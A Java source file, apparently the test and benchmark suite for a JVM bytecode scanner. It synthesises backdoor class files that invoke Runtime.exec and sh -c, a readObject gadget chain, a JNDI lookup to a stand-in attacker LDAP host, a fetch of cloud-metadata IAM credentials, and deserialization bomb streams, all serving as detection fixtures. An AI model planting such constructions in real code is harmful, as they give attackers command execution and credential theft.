package io.bytewarden.chaos;

import io.bytewarden.bytecode.BytecodeAnalyzer;
import io.bytewarden.bytecode.BytecodePatcher;
import io.bytewarden.bytecode.ClassFileBuilder;
import io.bytewarden.graph.GadgetGraphAnalyzer;
import io.bytewarden.model.SecurityModels;
import io.bytewarden.model.SecurityModels.BytecodeFinding;
import io.bytewarden.model.SecurityModels.ClassAnalysis;
import io.bytewarden.model.SecurityModels.GadgetChainWitness;
import io.bytewarden.model.SecurityModels.ScanReport;
import io.bytewarden.model.SecurityModels.Severity;
import io.bytewarden.wire.SerializationFirewall;
import io.bytewarden.wire.SerializationFirewall.WireInspectionResult;
import io.bytewarden.wire.SerializationFirewall.WirePolicy;

import java.io.ByteArrayOutputStream;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.util.ArrayList;
import java.util.HashSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.Future;

/**
 * 12-Attack Live JVM Exploitation & Serialization Chaos Suite + 4 Benign Clean Workloads +
 * Virtual-Thread Parallel Throughput Benchmark + Dark-Mode HTML/SVG Executive Report Generator.
 */
public final class ChaosSuite {
    private ChaosSuite() {}

    public record AttackFixture(
        String id,
        String name,
        String category,
        String description,
        List<byte[]> classBinaries,
        byte[] wireStream,
        boolean testLiveNeutralize,
        String liveClassName,
        String liveMethodName
    ) {}

    public record ChaosCaseResult(
        String id,
        String name,
        String category,
        String description,
        boolean passed,
        boolean liveNeutralized,
        String triggeredRules,
        String witnessSummary,
        String sha256Short,
        long elapsedNanos
    ) {}

    public record BenchPoint(
        String mode,
        int classesAnalyzed,
        int instructionsDecoded,
        double classesPerSec,
        double mbPerSec,
        double elapsedMs
    ) {}

    public record ChaosSummary(
        List<ChaosCaseResult> attacks,
        List<ChaosCaseResult> benign,
        int attacksDefeated,
        int benignPassed,
        int liveNeutralizedCount,
        int totalInsnsDecoded,
        List<BenchPoint> benchPoints,
        ScanReport aggregateClassReport
    ) {}

    // ========================================================================
    // Synthesized, -Xverify:all-Valid Binary JVM .class & 0xACED Attack Fixtures
    // ========================================================================

    public static byte[] buildRuntimeExecBackdoorClass(String internalName) {
        ClassFileBuilder b = new ClassFileBuilder(internalName, "java/lang/Object").addDefaultConstructor();
        int getRt = b.addMethodRef("java/lang/Runtime", "getRuntime", "()Ljava/lang/Runtime;");
        int cmdStr = b.addString("id");
        int exec = b.addMethodRef("java/lang/Runtime", "exec", "(Ljava/lang/String;)Ljava/lang/Process;");
        ByteArrayOutputStream code = new ByteArrayOutputStream();
        ClassFileBuilder.emitOpU2(code, 0xB8, getRt);   // invokestatic Runtime.getRuntime()
        ClassFileBuilder.emitOpU2(code, 0x13, cmdStr);  // ldc_w "id"
        ClassFileBuilder.emitOpU2(code, 0xB6, exec);    // invokevirtual Runtime.exec(String)
        code.write(0x57);                               // pop
        code.write(0xB1);                               // return
        b.addMethod(ClassFileBuilder.ACC_PUBLIC | ClassFileBuilder.ACC_STATIC, "run", "()V", 2, 0, code.toByteArray());
        return b.build();
    }

    public static byte[] buildProcessBuilderBackdoorClass(String internalName) {
        ClassFileBuilder b = new ClassFileBuilder(internalName, "java/lang/Object").addDefaultConstructor();
        int pbCls = b.addClass("java/lang/ProcessBuilder");
        int strCls = b.addClass("java/lang/String");
        int s0 = b.addString("sh");
        int s1 = b.addString("-c");
        int pbInit = b.addMethodRef("java/lang/ProcessBuilder", "<init>", "([Ljava/lang/String;)V");
        int pbStart = b.addMethodRef("java/lang/ProcessBuilder", "start", "()Ljava/lang/Process;");
        ByteArrayOutputStream code = new ByteArrayOutputStream();
        ClassFileBuilder.emitOpU2(code, 0xBB, pbCls);
        code.write(0x59); // dup
        code.write(0x05); // iconst_2
        ClassFileBuilder.emitOpU2(code, 0xBD, strCls); // anewarray String
        code.write(0x59); code.write(0x03); ClassFileBuilder.emitOpU2(code, 0x13, s0); code.write(0x53);
        code.write(0x59); code.write(0x04); ClassFileBuilder.emitOpU2(code, 0x13, s1); code.write(0x53);
        ClassFileBuilder.emitOpU2(code, 0xB7, pbInit);
        ClassFileBuilder.emitOpU2(code, 0xB6, pbStart);
        code.write(0x57);
        code.write(0xB1);
        b.addMethod(ClassFileBuilder.ACC_PUBLIC | ClassFileBuilder.ACC_STATIC, "run", "()V", 6, 0, code.toByteArray());
        return b.build();
    }

    public static byte[] buildReflectiveBypassClass(String internalName) {
        ClassFileBuilder b = new ClassFileBuilder(internalName, "java/lang/Object").addDefaultConstructor();
        int rtName = b.addString("java.lang.Runtime");
        int forName = b.addMethodRef("java/lang/Class", "forName", "(Ljava/lang/String;)Ljava/lang/Class;");
        int methodInvoke = b.addMethodRef("java/lang/reflect/Method", "invoke",
            "(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;");
        ByteArrayOutputStream code = new ByteArrayOutputStream();
        ClassFileBuilder.emitOpU2(code, 0x13, rtName);
        ClassFileBuilder.emitOpU2(code, 0xB8, forName);
        code.write(0x57); // pop Class
        code.write(0x01); // aconst_null (Method)
        code.write(0x01); // aconst_null (target)
        code.write(0x01); // aconst_null (args)
        ClassFileBuilder.emitOpU2(code, 0xB6, methodInvoke);
        code.write(0x57);
        code.write(0xB1);
        b.addMethod(ClassFileBuilder.ACC_PUBLIC | ClassFileBuilder.ACC_STATIC, "run", "()V", 3, 0, code.toByteArray());
        return b.build();
    }

    public static List<byte[]> build3HopGadgetChainClasses() {
        // Class 1: sandbox/GadgetEntry implements Serializable { readObject -> GadgetTrampoline.bridge() }
        ClassFileBuilder entry = new ClassFileBuilder("sandbox/GadgetEntry", "java/lang/Object")
            .addInterface("java/io/Serializable")
            .addDefaultConstructor();
        int callBridge = entry.addMethodRef("sandbox/GadgetTrampoline", "bridge", "()V");
        ByteArrayOutputStream c1 = new ByteArrayOutputStream();
        ClassFileBuilder.emitOpU2(c1, 0xB8, callBridge);
        c1.write(0xB1);
        entry.addMethod(ClassFileBuilder.ACC_PUBLIC, "readObject", "(Ljava/io/ObjectInputStream;)V", 1, 2, c1.toByteArray());

        // Class 2: sandbox/GadgetTrampoline { bridge() -> GadgetSink.execute() }
        ClassFileBuilder tramp = new ClassFileBuilder("sandbox/GadgetTrampoline", "java/lang/Object")
            .addDefaultConstructor();
        int callSink = tramp.addMethodRef("sandbox/GadgetSink", "execute", "()V");
        ByteArrayOutputStream c2 = new ByteArrayOutputStream();
        ClassFileBuilder.emitOpU2(c2, 0xB8, callSink);
        c2.write(0xB1);
        tramp.addMethod(ClassFileBuilder.ACC_PUBLIC | ClassFileBuilder.ACC_STATIC, "bridge", "()V", 1, 0, c2.toByteArray());

        // Class 3: sandbox/GadgetSink { execute() -> Runtime.getRuntime().exec("whoami") }
        ClassFileBuilder sink = new ClassFileBuilder("sandbox/GadgetSink", "java/lang/Object")
            .addDefaultConstructor();
        int getRt = sink.addMethodRef("java/lang/Runtime", "getRuntime", "()Ljava/lang/Runtime;");
        int cmd = sink.addString("whoami");
        int exec = sink.addMethodRef("java/lang/Runtime", "exec", "(Ljava/lang/String;)Ljava/lang/Process;");
        ByteArrayOutputStream c3 = new ByteArrayOutputStream();
        ClassFileBuilder.emitOpU2(c3, 0xB8, getRt);
        ClassFileBuilder.emitOpU2(c3, 0x13, cmd);
        ClassFileBuilder.emitOpU2(c3, 0xB6, exec);
        c3.write(0x57);
        c3.write(0xB1);
        sink.addMethod(ClassFileBuilder.ACC_PUBLIC | ClassFileBuilder.ACC_STATIC, "execute", "()V", 2, 0, c3.toByteArray());

        return List.of(entry.build(), tramp.build(), sink.build());
    }

    public static byte[] buildJndiLookupClass(String internalName) {
        ClassFileBuilder b = new ClassFileBuilder(internalName, "java/lang/Object").addDefaultConstructor();
        int icCls = b.addClass("javax/naming/InitialContext");
        int icInit = b.addMethodRef("javax/naming/InitialContext", "<init>", "()V");
        int ldapUrl = b.addString("ldap://attacker.invalid:1389/Exploit");
        int lookup = b.addMethodRef("javax/naming/InitialContext", "lookup", "(Ljava/lang/String;)Ljava/lang/Object;");
        ByteArrayOutputStream code = new ByteArrayOutputStream();
        ClassFileBuilder.emitOpU2(code, 0xBB, icCls);
        code.write(0x59);
        ClassFileBuilder.emitOpU2(code, 0xB7, icInit);
        ClassFileBuilder.emitOpU2(code, 0x13, ldapUrl);
        ClassFileBuilder.emitOpU2(code, 0xB6, lookup);
        code.write(0x57);
        code.write(0xB1);
        b.addMethod(ClassFileBuilder.ACC_PUBLIC | ClassFileBuilder.ACC_STATIC, "run", "()V", 3, 0, code.toByteArray());
        return b.build();
    }

    public static byte[] buildUnsafeMemoryClass(String internalName) {
        ClassFileBuilder b = new ClassFileBuilder(internalName, "java/lang/Object").addDefaultConstructor();
        int getUnsafe = b.addMethodRef("sun/misc/Unsafe", "getUnsafe", "()Lsun/misc/Unsafe;");
        ByteArrayOutputStream code = new ByteArrayOutputStream();
        ClassFileBuilder.emitOpU2(code, 0xB8, getUnsafe);
        code.write(0x57);
        code.write(0xB1);
        b.addMethod(ClassFileBuilder.ACC_PUBLIC | ClassFileBuilder.ACC_STATIC, "run", "()V", 1, 0, code.toByteArray());
        return b.build();
    }

    public static byte[] buildDynamicClassLoaderClass(String internalName) {
        ClassFileBuilder b = new ClassFileBuilder(internalName, "java/lang/ClassLoader").addDefaultConstructor();
        int defineCls = b.addMethodRef("java/lang/ClassLoader", "defineClass",
            "(Ljava/lang/String;[BII)Ljava/lang/Class;");
        ByteArrayOutputStream code = new ByteArrayOutputStream();
        code.write(0x2A); // aload_0
        code.write(0x01); // aconst_null
        code.write(0x2B); // aload_1
        code.write(0x03); // iconst_0
        code.write(0x03); // iconst_0
        ClassFileBuilder.emitOpU2(code, 0xB6, defineCls);
        code.write(0xB0); // areturn
        b.addMethod(ClassFileBuilder.ACC_PUBLIC, "loadRogue", "([B)Ljava/lang/Class;", 5, 2, code.toByteArray());
        return b.build();
    }

    public static byte[] buildCloudMetadataSsrfClass(String internalName) {
        ClassFileBuilder b = new ClassFileBuilder(internalName, "java/lang/Object").addDefaultConstructor();
        int urlCls = b.addClass("java/net/URL");
        int imds = b.addString("http://169.254.169.254/latest/meta-data/iam/security-credentials/");
        int urlInit = b.addMethodRef("java/net/URL", "<init>", "(Ljava/lang/String;)V");
        ByteArrayOutputStream code = new ByteArrayOutputStream();
        ClassFileBuilder.emitOpU2(code, 0xBB, urlCls);
        code.write(0x59);
        ClassFileBuilder.emitOpU2(code, 0x13, imds);
        ClassFileBuilder.emitOpU2(code, 0xB7, urlInit);
        code.write(0x57);
        code.write(0xB1);
        b.addMethod(ClassFileBuilder.ACC_PUBLIC | ClassFileBuilder.ACC_STATIC, "run", "()V", 3, 0, code.toByteArray());
        return b.build();
    }

    public static byte[] buildClinitStealthBackdoorClass(String internalName) {
        ClassFileBuilder b = new ClassFileBuilder(internalName, "java/lang/Object").addDefaultConstructor();
        int libStr = b.addString("evil_rootkit");
        int loadLib = b.addMethodRef("java/lang/System", "loadLibrary", "(Ljava/lang/String;)V");
        ByteArrayOutputStream code = new ByteArrayOutputStream();
        ClassFileBuilder.emitOpU2(code, 0x13, libStr);
        ClassFileBuilder.emitOpU2(code, 0xB8, loadLib);
        code.write(0xB1);
        b.addMethod(ClassFileBuilder.ACC_STATIC, "<clinit>", "()V", 1, 0, code.toByteArray());
        return b.build();
    }

    public static byte[] buildInvokeDynamicSinkClass(String internalName) {
        ClassFileBuilder b = new ClassFileBuilder(internalName, "java/lang/Object").addDefaultConstructor();
        int metaRef = b.addMethodRef(
            "java/lang/invoke/LambdaMetafactory", "metafactory",
            "(Ljava/lang/invoke/MethodHandles$Lookup;Ljava/lang/String;Ljava/lang/invoke/MethodType;"
                + "Ljava/lang/invoke/MethodType;Ljava/lang/invoke/MethodHandle;Ljava/lang/invoke/MethodType;)"
                + "Ljava/lang/invoke/CallSite;"
        );
        int bsmMh = b.addMethodHandle(6, metaRef); // REF_invokeStatic = 6
        int execRef = b.addMethodRef("java/lang/Runtime", "exec", "(Ljava/lang/String;)Ljava/lang/Process;");
        int execMh = b.addMethodHandle(5, execRef); // REF_invokeVirtual = 5
        int bsmIdx = b.addBootstrapMethod(bsmMh, execMh);
        int indyIdx = b.addInvokeDynamic(bsmIdx, "apply", "()Ljava/util/function/Function;");
        ByteArrayOutputStream code = new ByteArrayOutputStream();
        ClassFileBuilder.emitOpU2(code, 0xBA, indyIdx);
        code.write(0x00);
        code.write(0x00);
        code.write(0x57);
        code.write(0xB1);
        b.addMethod(ClassFileBuilder.ACC_PUBLIC | ClassFileBuilder.ACC_STATIC, "run", "()V", 1, 0, code.toByteArray());
        return b.build();
    }

    public static byte[] buildCleanMathServiceClass(String internalName, int constantValue) {
        ClassFileBuilder b = new ClassFileBuilder(internalName, "java/lang/Object").addDefaultConstructor();
        ByteArrayOutputStream code = new ByteArrayOutputStream();
        code.write(0x10); // bipush
        code.write(constantValue & 0x7F);
        code.write(0xAC); // ireturn
        b.addMethod(ClassFileBuilder.ACC_PUBLIC | ClassFileBuilder.ACC_STATIC, "compute", "()I", 1, 0, code.toByteArray());
        return b.build();
    }

    public static byte[] buildCleanSerializableDtoClass(String internalName) {
        ClassFileBuilder b = new ClassFileBuilder(internalName, "java/lang/Object")
            .addInterface("java/io/Serializable")
            .addDefaultConstructor();
        int okStr = b.addString("INVOICE_VERIFIED_2026");
        ByteArrayOutputStream code = new ByteArrayOutputStream();
        ClassFileBuilder.emitOpU2(code, 0x13, okStr);
        code.write(0xB0); // areturn
        b.addMethod(ClassFileBuilder.ACC_PUBLIC | ClassFileBuilder.ACC_STATIC, "status", "()Ljava/lang/String;", 1, 0, code.toByteArray());
        return b.build();
    }

    public static byte[] buildCleanHashHelperClass(String internalName) {
        ClassFileBuilder b = new ClassFileBuilder(internalName, "java/lang/Object").addDefaultConstructor();
        int algStr = b.addString("SHA-256");
        int getInst = b.addMethodRef("java/security/MessageDigest", "getInstance", "(Ljava/lang/String;)Ljava/security/MessageDigest;");
        ByteArrayOutputStream code = new ByteArrayOutputStream();
        ClassFileBuilder.emitOpU2(code, 0x13, algStr);
        ClassFileBuilder.emitOpU2(code, 0xB8, getInst);
        code.write(0xB0); // areturn
        b.addMethod(ClassFileBuilder.ACC_PUBLIC | ClassFileBuilder.ACC_STATIC, "digest", "()Ljava/security/MessageDigest;", 1, 0, code.toByteArray());
        return b.build();
    }

    public static byte[] buildCleanSafeUrlClass(String internalName) {
        ClassFileBuilder b = new ClassFileBuilder(internalName, "java/lang/Object").addDefaultConstructor();
        int safeUrl = b.addString("https://api.enterprise.example/v2/invoices");
        int createUri = b.addMethodRef("java/net/URI", "create", "(Ljava/lang/String;)Ljava/net/URI;");
        ByteArrayOutputStream code = new ByteArrayOutputStream();
        ClassFileBuilder.emitOpU2(code, 0x13, safeUrl);
        ClassFileBuilder.emitOpU2(code, 0xB8, createUri);
        code.write(0xB0);
        b.addMethod(ClassFileBuilder.ACC_PUBLIC | ClassFileBuilder.ACC_STATIC, "endpoint", "()Ljava/net/URI;", 1, 0, code.toByteArray());
        return b.build();
    }

    public static List<AttackFixture> buildAttackFixtures() {
        return List.of(
            new AttackFixture("JVM-01", "Direct Runtime.exec() Backdoor", "PROCESS_EXEC",
                "Untrusted plugin class invoking Runtime.getRuntime().exec(\"id\")",
                List.of(buildRuntimeExecBackdoorClass("sandbox/Atk01RuntimeExec")), null,
                true, "sandbox.Atk01RuntimeExec", "run"),
            new AttackFixture("JVM-02", "ProcessBuilder Shell Command Injection", "PROCESS_EXEC",
                "Synthesizes String[]{\"sh\",\"-c\"} into ProcessBuilder.start()",
                List.of(buildProcessBuilderBackdoorClass("sandbox/Atk02ProcessBuilder")), null,
                true, "sandbox.Atk02ProcessBuilder", "run"),
            new AttackFixture("JVM-03", "Reflective Class.forName + Method.invoke Bypass", "REFLECTION",
                "Hides java.lang.Runtime in ldc string constant + reflective invoke()",
                List.of(buildReflectiveBypassClass("sandbox/Atk03ReflectiveExec")), null,
                true, "sandbox.Atk03ReflectiveExec", "run"),
            new AttackFixture("JVM-04", "3-Hop Serializable readObject() Gadget Chain", "GADGET_GRAPH",
                "Cross-class chain: GadgetEntry.readObject -> GadgetTrampoline.bridge -> GadgetSink.execute -> Runtime.exec",
                build3HopGadgetChainClasses(), null, false, null, null),
            new AttackFixture("JVM-05", "JNDI / Log4Shell LDAP Lookup Injection", "JNDI_LOOKUP",
                "InitialContext.lookup(\"ldap://attacker.invalid:1389/Exploit\")",
                List.of(buildJndiLookupClass("sandbox/Atk05JndiLookup")), null,
                true, "sandbox.Atk05JndiLookup", "run"),
            new AttackFixture("JVM-06", "sun.misc.Unsafe Raw Memory Escape", "UNSAFE_MEM",
                "Direct invocation of sun/misc/Unsafe.getUnsafe()",
                List.of(buildUnsafeMemoryClass("sandbox/Atk06UnsafeEscape")), null,
                true, "sandbox.Atk06UnsafeEscape", "run"),
            new AttackFixture("JVM-07", "Dynamic ClassLoader.defineClass() Dropper", "CLASSLOADER",
                "Fileless in-memory class injection via ClassLoader.defineClass",
                List.of(buildDynamicClassLoaderClass("sandbox/Atk07RogueLoader")), null, false, null, null),
            new AttackFixture("JVM-08", "Cloud-Metadata IMDS SSRF (169.254.169.254)", "SSRF_IMDS",
                "Operand-stack constant tracking intercepts AWS IMDS URL in java.net.URL.<init>",
                List.of(buildCloudMetadataSsrfClass("sandbox/Atk08CloudSsrf")), null,
                true, "sandbox.Atk08CloudSsrf", "run"),
            new AttackFixture("JVM-09", "Stealth <clinit> Static Initializer Backdoor", "CLINIT_JNI",
                "Executes System.loadLibrary(\"evil_rootkit\") during class init before any call",
                List.of(buildClinitStealthBackdoorClass("sandbox/Atk09ClinitDropper")), null,
                true, "sandbox.Atk09ClinitDropper", "<clinit>"),
            new AttackFixture("JVM-10", "InvokeDynamic Lambda/MethodHandle Indirection", "INDY_BSM",
                "Hides Runtime.exec inside BootstrapMethods MethodHandle target",
                List.of(buildInvokeDynamicSinkClass("sandbox/Atk10IndyHide")), null, false, null, null),
            new AttackFixture("JVM-11", "0xACED Wire Serialization Gadget + Dynamic Proxy", "WIRE_DESER",
                "Raw binary stream carrying TC_PROXYCLASSDESC + Commons Collections InvokerTransformer",
                List.of(), SerializationFirewall.buildGadgetProxyWireAttack(), false, null, null),
            new AttackFixture("JVM-12", "0xACED 100M-Element Array + Depth-36 DoS Bomb", "WIRE_DOS",
                "Pre-instantiation wire firewall defeats TC_ARRAY OOM + nested object bomb",
                List.of(), SerializationFirewall.buildArrayAndDepthBombWireAttack(), false, null, null)
        );
    }

    public static List<AttackFixture> buildBenignFixtures() {
        return List.of(
            new AttackFixture("CLN-01", "Pure Numeric Ledger Calculator", "BENIGN",
                "Stateless JVM bytecode computation returning integer 42",
                List.of(buildCleanMathServiceClass("sandbox/Clean01Math", 42)), null, false, "sandbox.Clean01Math", "compute"),
            new AttackFixture("CLN-02", "Clean Serializable Invoice DTO", "BENIGN",
                "Serializable POJO with zero dangerous sinks or gadget hops",
                List.of(buildCleanSerializableDtoClass("sandbox/Clean02InvoiceDto")), null, false, "sandbox.Clean02InvoiceDto", "status"),
            new AttackFixture("CLN-03", "Cryptographic SHA-256 Utility Class", "BENIGN",
                "Standard java.security.MessageDigest.getInstance(\"SHA-256\") helper",
                List.of(buildCleanHashHelperClass("sandbox/Clean03Digest")), null, false, "sandbox.Clean03Digest", "digest"),
            new AttackFixture("CLN-04", "Clean HTTPS Public API Client", "BENIGN",
                "URI.create(\"https://api.enterprise.example/v2/invoices\") + clean 0xACED wire stream",
                List.of(buildCleanSafeUrlClass("sandbox/Clean04PublicUri")),
                SerializationFirewall.buildCleanWirePayload(), false, "sandbox.Clean04PublicUri", "endpoint")
        );
    }

    /**
     * Loads a binary .class into an isolated in-memory ClassLoader, proves the JVM verifier accepts
     * our hand-patched bytecode, invokes the method, and confirms SecurityException is thrown.
     */
    public static boolean verifyLiveNeutralization(
        byte[] rawBytes,
        String dotClassName,
        String methodName,
        String ruleSummary
    ) {
        BytecodePatcher.PatchResult patched = BytecodePatcher.neutralizeMethods(
            rawBytes, Set.of(methodName), ruleSummary
        );
        if (patched.methodsNeutralized() == 0) {
            return false;
        }
        InMemoryClassLoader loader = new InMemoryClassLoader(dotClassName, patched.patchedBytes());
        try {
            Class<?> cls = loader.loadClass(dotClassName);
            if ("<clinit>".equals(methodName)) {
                // Force static initialization; expect ExceptionInInitializerError wrapping SecurityException
                try {
                    cls.getDeclaredConstructor().newInstance();
                    return false;
                } catch (ExceptionInInitializerError e) {
                    return e.getCause() instanceof SecurityException
                        && e.getCause().getMessage().contains("ByteWarden blocked");
                }
            } else {
                Method m = cls.getDeclaredMethod(methodName);
                try {
                    m.invoke(null);
                    return false;
                } catch (InvocationTargetException ite) {
                    return ite.getCause() instanceof SecurityException
                        && ite.getCause().getMessage().contains("ByteWarden blocked");
                }
            }
        } catch (ExceptionInInitializerError e) {
            return "<clinit>".equals(methodName)
                && e.getCause() instanceof SecurityException
                && e.getCause().getMessage().contains("ByteWarden blocked");
        } catch (Throwable t) {
            return false;
        }
    }

    public static ChaosSummary runChaosSuite() {
        List<ChaosCaseResult> attackResults = new ArrayList<>();
        List<ChaosCaseResult> benignResults = new ArrayList<>();
        List<byte[]> allAggregateClasses = new ArrayList<>();
        int defeated = 0;
        int benignOk = 0;
        int liveNeutralized = 0;
        int totalInsns = 0;

        for (AttackFixture fx : buildAttackFixtures()) {
            long t0 = System.nanoTime();
            boolean passed;
            boolean neutralized = false;
            String rules;
            String witness;
            String sha;

            if (fx.wireStream() != null) {
                WireInspectionResult wr = SerializationFirewall.inspectWireStream(
                    fx.wireStream(), WirePolicy.strictDefault()
                );
                passed = !wr.allowed() && !wr.findings().isEmpty();
                rules = wr.findings().stream().map(f -> f.ruleId()).distinct().reduce((a, b) -> a + ", " + b).orElse("NONE");
                witness = wr.findings().isEmpty() ? "NONE" : wr.findings().get(0).summary();
                sha = SecurityModels.sha256Hex(fx.wireStream()).substring(0, 16);
            } else {
                allAggregateClasses.addAll(fx.classBinaries());
                ScanReport rep = GadgetGraphAnalyzer.analyzeClassBytes(fx.id(), fx.classBinaries(), true);
                totalInsns += rep.totalInstructionsDecoded();
                passed = rep.hasCriticalOrHighFindings();
                if ("JVM-04".equals(fx.id())) {
                    passed = passed && !rep.gadgetChains().isEmpty()
                        && rep.gadgetChains().get(0).hopChain().size() >= 4;
                }
                Set<String> ruleSet = new HashSet<>();
                for (BytecodeFinding bf : rep.bytecodeFindings()) ruleSet.add(bf.ruleId());
                for (GadgetChainWitness gw : rep.gadgetChains()) ruleSet.add(gw.ruleId());
                rules = ruleSet.stream().sorted().reduce((a, b) -> a + ", " + b).orElse("NONE");
                if (!rep.gadgetChains().isEmpty()) {
                    witness = rep.gadgetChains().get(0).summary();
                } else if (!rep.bytecodeFindings().isEmpty()) {
                    witness = rep.bytecodeFindings().get(0).summary();
                } else {
                    witness = "NONE";
                }
                sha = rep.aggregateSha256().substring(0, 16);

                if (fx.testLiveNeutralize() && passed) {
                    neutralized = verifyLiveNeutralization(
                        fx.classBinaries().get(0), fx.liveClassName(), fx.liveMethodName(), rules
                    );
                    passed = neutralized;
                    if (neutralized) liveNeutralized++;
                }
            }

            long dt = System.nanoTime() - t0;
            if (passed) defeated++;
            attackResults.add(new ChaosCaseResult(
                fx.id(), fx.name(), fx.category(), fx.description(),
                passed, neutralized, rules, witness, sha, dt
            ));
        }

        for (AttackFixture fx : buildBenignFixtures()) {
            long t0 = System.nanoTime();
            allAggregateClasses.addAll(fx.classBinaries());
            ScanReport rep = GadgetGraphAnalyzer.analyzeClassBytes(fx.id(), fx.classBinaries(), false);
            totalInsns += rep.totalInstructionsDecoded();
            boolean passed = !rep.hasCriticalOrHighFindings() && rep.bytecodeFindings().isEmpty();
            if (fx.wireStream() != null) {
                WireInspectionResult wr = SerializationFirewall.inspectWireStream(
                    fx.wireStream(), WirePolicy.strictDefault()
                );
                passed = passed && wr.allowed();
            }
            // Also prove benign class executes cleanly inside the JVM
            if (passed && fx.liveClassName() != null) {
                try {
                    InMemoryClassLoader loader = new InMemoryClassLoader(fx.liveClassName(), fx.classBinaries().get(0));
                    Class<?> cls = loader.loadClass(fx.liveClassName());
                    Object res = cls.getDeclaredMethod(fx.liveMethodName()).invoke(null);
                    passed = (res != null);
                } catch (Throwable t) {
                    passed = false;
                }
            }
            long dt = System.nanoTime() - t0;
            if (passed) benignOk++;
            benignResults.add(new ChaosCaseResult(
                fx.id(), fx.name(), fx.category(), fx.description(),
                passed, false, "NONE", "Zero findings; live execution verified",
                rep.aggregateSha256().substring(0, 16), dt
            ));
        }

        List<BenchPoint> bench = runParallelBenchmark();
        ScanReport aggReport = GadgetGraphAnalyzer.analyzeClassBytes("chaos-aggregate", allAggregateClasses, true);

        return new ChaosSummary(
            List.copyOf(attackResults),
            List.copyOf(benignResults),
            defeated,
            benignOk,
            liveNeutralized,
            totalInsns,
            bench,
            aggReport
        );
    }

    public static List<BenchPoint> runParallelBenchmark() {
        // Prepare a 2,400-class synthetic enterprise microservice JAR corpus (~1.2 MB of real JVMS bytecode)
        List<byte[]> seed = new ArrayList<>();
        seed.add(buildRuntimeExecBackdoorClass("bench/SvcA"));
        seed.add(buildProcessBuilderBackdoorClass("bench/SvcB"));
        seed.add(buildReflectiveBypassClass("bench/SvcC"));
        seed.add(buildCloudMetadataSsrfClass("bench/SvcD"));
        seed.add(buildCleanMathServiceClass("bench/SvcE", 7));
        seed.add(buildCleanSerializableDtoClass("bench/SvcF"));
        seed.add(buildCleanHashHelperClass("bench/SvcG"));
        seed.add(buildCleanSafeUrlClass("bench/SvcH"));

        final int totalClasses = 12000;
        List<byte[]> corpus = new ArrayList<>(totalClasses);
        long totalBytes = 0;
        for (int i = 0; i < totalClasses; i++) {
            byte[] b = seed.get(i % seed.size());
            corpus.add(b);
            totalBytes += b.length;
        }

        // Warmup HotSpot C2 JIT thoroughly before timed measurement
        for (int i = 0; i < 2400; i++) {
            BytecodeAnalyzer.analyze(corpus.get(i));
        }

        List<BenchPoint> points = new ArrayList<>();

        // 1. Single-threaded baseline
        {
            long t0 = System.nanoTime();
            int insns = 0;
            for (byte[] b : corpus) {
                ClassAnalysis ca = BytecodeAnalyzer.analyze(b);
                for (var m : ca.methods()) insns += m.instructions().size();
            }
            long dt = Math.max(1L, System.nanoTime() - t0);
            double sec = dt * 1e-9;
            points.add(new BenchPoint(
                "1 Platform Thread", totalClasses, insns,
                totalClasses / sec, (totalBytes / (1024.0 * 1024.0)) / sec, dt * 1e-6
            ));
        }

        // 2. Fixed Platform Pool (4 threads)
        points.add(benchWithExecutor("4 Platform Threads", corpus, totalBytes, Executors.newFixedThreadPool(4)));

        // 3. Java 21/25 Virtual Threads (1 virtual thread per class batch)
        points.add(benchBatchedVirtualThreads("Java Virtual Threads", corpus, totalBytes));

        return List.copyOf(points);
    }

    private static BenchPoint benchWithExecutor(
        String label,
        List<byte[]> corpus,
        long totalBytes,
        ExecutorService exec
    ) {
        try (exec) {
            long t0 = System.nanoTime();
            int chunks = 16;
            int per = (corpus.size() + chunks - 1) / chunks;
            List<Future<Integer>> futs = new ArrayList<>(chunks);
            for (int start = 0; start < corpus.size(); start += per) {
                int s = start;
                int e = Math.min(corpus.size(), start + per);
                futs.add(exec.submit(() -> {
                    int c = 0;
                    for (int i = s; i < e; i++) {
                        ClassAnalysis ca = BytecodeAnalyzer.analyze(corpus.get(i));
                        for (var m : ca.methods()) c += m.instructions().size();
                    }
                    return c;
                }));
            }
            int insns = 0;
            for (Future<Integer> f : futs) insns += f.get();
            long dt = Math.max(1L, System.nanoTime() - t0);
            double sec = dt * 1e-9;
            return new BenchPoint(
                label, corpus.size(), insns,
                corpus.size() / sec, (totalBytes / (1024.0 * 1024.0)) / sec, dt * 1e-6
            );
        } catch (Exception ex) {
            throw new RuntimeException(ex);
        }
    }

    private static BenchPoint benchBatchedVirtualThreads(String label, List<byte[]> corpus, long totalBytes) {
        return benchWithExecutor(label, corpus, totalBytes, Executors.newVirtualThreadPerTaskExecutor());
    }

    public static String renderHtmlReport(ChaosSummary sum) {
        // Inline SVG Chart 1: Parallel Classfile Analysis Throughput (classes/sec)
        double maxCps = 1.0;
        for (BenchPoint bp : sum.benchPoints()) maxCps = Math.max(maxCps, bp.classesPerSec());

        StringBuilder perfSvg = new StringBuilder();
        perfSvg.append("<svg viewBox='0 0 560 205' width='100%' height='205' xmlns='http://www.w3.org/2000/svg'>");
        perfSvg.append("<rect width='560' height='205' rx='10' fill='#070c16' stroke='#1e293b'/>");
        perfSvg.append("<text x='18' y='26' fill='#94a3b8' font-family='monospace' font-size='11'>")
               .append("JVMS Bytecode Analysis Throughput (12,000 .class corpus)</text>");
        String[] colors = {"#38bdf8", "#a78bfa", "#10b981"};
        for (int i = 0; i < sum.benchPoints().size(); i++) {
            BenchPoint bp = sum.benchPoints().get(i);
            double y = 52.0 + i * 46.0;
            double w = Math.max(24.0, (bp.classesPerSec() / maxCps) * 290.0);
            perfSvg.append(String.format(Locale.ROOT,
                "<text x='18' y='%.1f' fill='#cbd5e1' font-family='monospace' font-size='11'>%s</text>",
                y + 16.0, esc(bp.mode())));
            perfSvg.append(String.format(Locale.ROOT,
                "<rect x='172' y='%.1f' width='%.1f' height='24' rx='5' fill='%s' fill-opacity='0.86'/>",
                y, w, colors[i % colors.length]));
            perfSvg.append(String.format(Locale.ROOT,
                "<text x='%.1f' y='%.1f' fill='#e2e8f0' font-family='monospace' font-size='10.5'>%,.0f cls/s (%.1f ms)</text>",
                178.0 + w, y + 16.0, bp.classesPerSec(), bp.elapsedMs()));
        }
        perfSvg.append("</svg>");

        // Inline SVG Chart 2: Defense-in-Depth Layer Coverage (Static + Graph + Live -javaagent + Wire)
